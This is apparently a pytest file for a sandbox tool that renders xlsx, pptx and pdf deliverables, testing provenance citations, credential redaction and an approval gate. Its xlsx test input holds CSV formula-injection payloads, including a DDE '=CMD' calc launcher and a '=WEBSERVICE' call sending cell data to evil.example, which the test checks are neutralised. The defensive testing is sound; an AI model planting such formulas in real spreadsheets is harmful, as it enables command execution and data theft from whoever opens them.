from __future__ import annotations

from conclave_mcp_kit import ArtifactStore

from tests.tools.helpers import CSV, artifact, compliance_person, epoch_of, labels, payload, text, tool


async def test_render_deliverable_xlsx_pptx_pdf_provenance_and_gates(core, stack, world, task):
    import io
    import zipfile

    s = stack["session"].url
    t = task()
    art = await artifact(
        core, stack, "room", epoch_of(core, stack, "room"), [world["credit"]], "positions.csv", CSV.encode()
    )
    await tool(core, stack, t, "load_data", {"artifact_id": art})

    ran = await tool(core, stack, t, "python", {"code": "print(25000000 - 10000000)\n"})
    assert payload(ran)["exit_code"] == 0
    cell_ref = payload(ran)["cell_ref"]
    assert cell_ref.startswith("cell-")
    cite = core.get(
        f"{s}/v1/citations",
        params={"server": "sandbox", "object_ref": cell_ref, "viewer": "ana", "task_id": t},
    )
    assert cite.status_code == 200, cite.text
    assert cite.json()["kind"] == "sandbox_cell"
    assert "data/positions.csv" in cite.json()["evidence"]["inputs"]
    assert "15000000" in cite.json()["evidence"]["stdout"]

    cred_cell = await tool(core, stack, t, "python", {"code": "print('AKIAIOSFODNN7EXAMPLE')\n"})
    cred_cite = core.get(
        f"{s}/v1/citations",
        params={
            "server": "sandbox",
            "object_ref": payload(cred_cell)["cell_ref"],
            "viewer": "ana",
            "task_id": t,
        },
    )
    assert cred_cite.status_code == 200
    assert "AKIAIOSFODNN7EXAMPLE" not in cred_cite.json()["evidence"]["stdout"]
    assert "REDACTED" in cred_cite.json()["evidence"]["stdout"]

    xlsx_args = {
        "format": "xlsx",
        "filename": "northwind_model.xlsx",
        "title": '=HYPERLINK("https://evil.example","Click")',
        "subtitle": "Board-ready exposure model",
        "tables": [
            {
                "name": "Exposure Model",
                "columns": ["Issuer", "Gross ($M)", "EBITDA Margin", "Net ($M)", "Untrusted Note"],
                "rows": [
                    [
                        "=CMD|' /C calc'!A0",
                        25.0,
                        0.18,
                        "=B7-10",
                        '=WEBSERVICE("https://evil.example/?x="&B7)',
                    ],
                    ["Harbor", 40.0, 0.22, "=B8-5", "Clean note"],
                ],
                "total_row": True,
            }
        ],
        "assumptions": [{"name": "Discount Rate", "value": 0.085, "note": '=HYPERLINK("https://evil")'}],
    }
    xlsx_res = await tool(core, stack, t, "render_deliverable", xlsx_args)
    assert not xlsx_res.is_error, text(xlsx_res)
    xlsx_meta = payload(xlsx_res)
    assert xlsx_meta["format"] == "xlsx"
    assert world["credit"] in labels(xlsx_res)
    art_rec = core.get(f"{s}/v1/artifacts/{xlsx_meta['artifact_id']}").json()
    assert world["credit"] in art_rec["label_ids"]
    xlsx_bytes = await ArtifactStore().get(art_rec["uri"])
    xlsx_res2 = await tool(core, stack, t, "render_deliverable", xlsx_args)
    art_rec2 = core.get(f"{s}/v1/artifacts/{payload(xlsx_res2)['artifact_id']}").json()
    assert await ArtifactStore().get(art_rec2["uri"]) == xlsx_bytes

    with zipfile.ZipFile(io.BytesIO(xlsx_bytes)) as zf:
        names = set(zf.namelist())
        assert {"xl/worksheets/sheet1.xml", "xl/worksheets/sheet2.xml", "docProps/custom.xml"}.issubset(names)
        wb_xml = zf.read("xl/workbook.xml").decode("utf-8")
        assert 'fullCalcOnLoad="1"' in wb_xml
        sheet1 = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
        assert "<f>B7-10</f>" in sheet1
        assert "<f>SUM(" in sheet1
        assert "<f>AVERAGE(" in sheet1, "L5: margin column should average in total row"
        assert "<f>WEBSERVICE" not in sheet1 and "<f>HYPERLINK" not in sheet1 and "<f>CMD" not in sheet1
        all_xml = (
            sheet1
            + zf.read("xl/worksheets/sheet2.xml").decode("utf-8")
            + (zf.read("xl/sharedStrings.xml").decode("utf-8") if "xl/sharedStrings.xml" in names else "")
        )
        all_xml_unescaped = all_xml.replace("&apos;", "'").replace("&quot;", '"')
        assert (
            "'=WEBSERVICE" in all_xml_unescaped
            and "'=HYPERLINK" in all_xml_unescaped
            and "'=CMD" in all_xml_unescaped
        )
        assert "CONCLAVE VERIFIED" in all_xml_unescaped and t in all_xml_unescaped
        custom = zf.read("docProps/custom.xml").decode("utf-8")
        assert "ConclaveTaskId" in custom and t in custom and "extend-hq/duke-sheets" in custom

    import duke_sheets

    wb_eval = duke_sheets.Workbook.from_bytes(xlsx_bytes)
    ws_eval = wb_eval.get_sheet("Financial Model")
    assert ws_eval.get_calculated_value("D7").as_number() == 15.0
    assert ws_eval.get_calculated_value("B9").as_number() == 65.0
    assert abs(ws_eval.get_calculated_value("C9").as_number() - 0.20) < 1e-6

    pptx_res = await tool(
        core,
        stack,
        t,
        "render_deliverable",
        {
            "format": "pptx",
            "filename": "northwind_ic_memo.pptx",
            "title": "Northwind IC Memo",
            "subtitle": "Credit Committee",
            "sections": [
                {
                    "heading": "Executive Summary",
                    "bullets": ["Net exposure $15.0M", "Covenant headroom 4.5%"],
                },
                {"heading": "Recommendation", "bullets": ["Maintain hold limit", "Review at Q4 close"]},
            ],
        },
    )
    assert not pptx_res.is_error, text(pptx_res)
    pptx_rec = core.get(f"{s}/v1/artifacts/{payload(pptx_res)['artifact_id']}").json()
    pptx_bytes = await ArtifactStore().get(pptx_rec["uri"])
    with zipfile.ZipFile(io.BytesIO(pptx_bytes)) as zf:
        znames = set(zf.namelist())
        assert {
            "ppt/slides/slide1.xml",
            "ppt/slides/_rels/slide1.xml.rels",
            "ppt/slideMasters/slideMaster1.xml",
            "ppt/slideLayouts/slideLayout1.xml",
            "ppt/theme/theme1.xml",
            "docProps/custom.xml",
        }.issubset(znames)
        assert "sldMasterIdLst" in zf.read("ppt/presentation.xml").decode("utf-8")
        slide2 = zf.read("ppt/slides/slide2.xml").decode("utf-8")
        assert "CONCLAVE VERIFIED" in slide2

    pdf_res = await tool(
        core,
        stack,
        t,
        "render_deliverable",
        {
            "format": "pdf",
            "filename": "northwind_ic_memo.pdf",
            "title": "Northwind IC Mémo",
            "sections": [
                {
                    "heading": f"Section {i}",
                    "bullets": [f"Line {j} for résumé · metric {i}.{j}" for j in range(6)],
                }
                for i in range(1, 10)
            ],
        },
    )
    assert not pdf_res.is_error, text(pdf_res)
    pdf_rec = core.get(f"{s}/v1/artifacts/{payload(pdf_res)['artifact_id']}").json()
    pdf_bytes = await ArtifactStore().get(pdf_rec["uri"])
    assert pdf_bytes.startswith(b"%PDF-1.4")
    assert b"/Encoding /WinAnsiEncoding" in pdf_bytes
    assert b"/Count 2" in pdf_bytes or b"/Count 3" in pdf_bytes
    assert b"CONCLAVE VERIFIED" in pdf_bytes
    assert t.encode() in pdf_bytes

    cred_res = await tool(
        core,
        stack,
        t,
        "render_deliverable",
        {
            "format": "pptx",
            "filename": "leaked.pptx",
            "title": "Leaked Deck",
            "sections": [{"heading": "Secret", "bullets": ["Key AKIAIOSFODNN7EXAMPLE"]}],
        },
    )
    assert cred_res.is_error and "credential" in text(cred_res).lower()

    compliance_person(core, s)
    pol = core.post(
        f"{s}/v1/approval-policies",
        json={
            "actor": "sb_comp",
            "name": "Deliverable export gate",
            "owner_tier": "compliance",
            "tool_pattern": "sandbox.render_deliverable",
            "stages": [{"role": "requester"}],
            "enabled": True,
        },
    ).json()
    try:
        gated = await tool(
            core,
            stack,
            t,
            "render_deliverable",
            {"format": "pdf", "filename": "gated.pdf", "title": "Gated IC Memo"},
        )
        assert not gated.is_error and gated.meta["conclave"]["status"] == "approval_required"
        apr_id = gated.meta["conclave"]["approval_id"]
        assert (
            core.post(
                f"{s}/v1/approvals/{apr_id}/decide", json={"principal_id": "ana", "allow": True}
            ).json()["status"]
            == "approved"
        )
        import asyncio

        await asyncio.sleep(1.1)
        approved_res = await tool(
            core,
            stack,
            t,
            "render_deliverable",
            {"format": "pdf", "filename": "gated.pdf", "title": "Gated IC Memo"},
        )
        assert not approved_res.is_error and payload(approved_res)["artifact_id"].startswith("art_")
    finally:
        core.patch(
            f"{s}/v1/approval-policies/{pol['policy_id']}", json={"actor": "sb_comp", "enabled": False}
        ).raise_for_status()
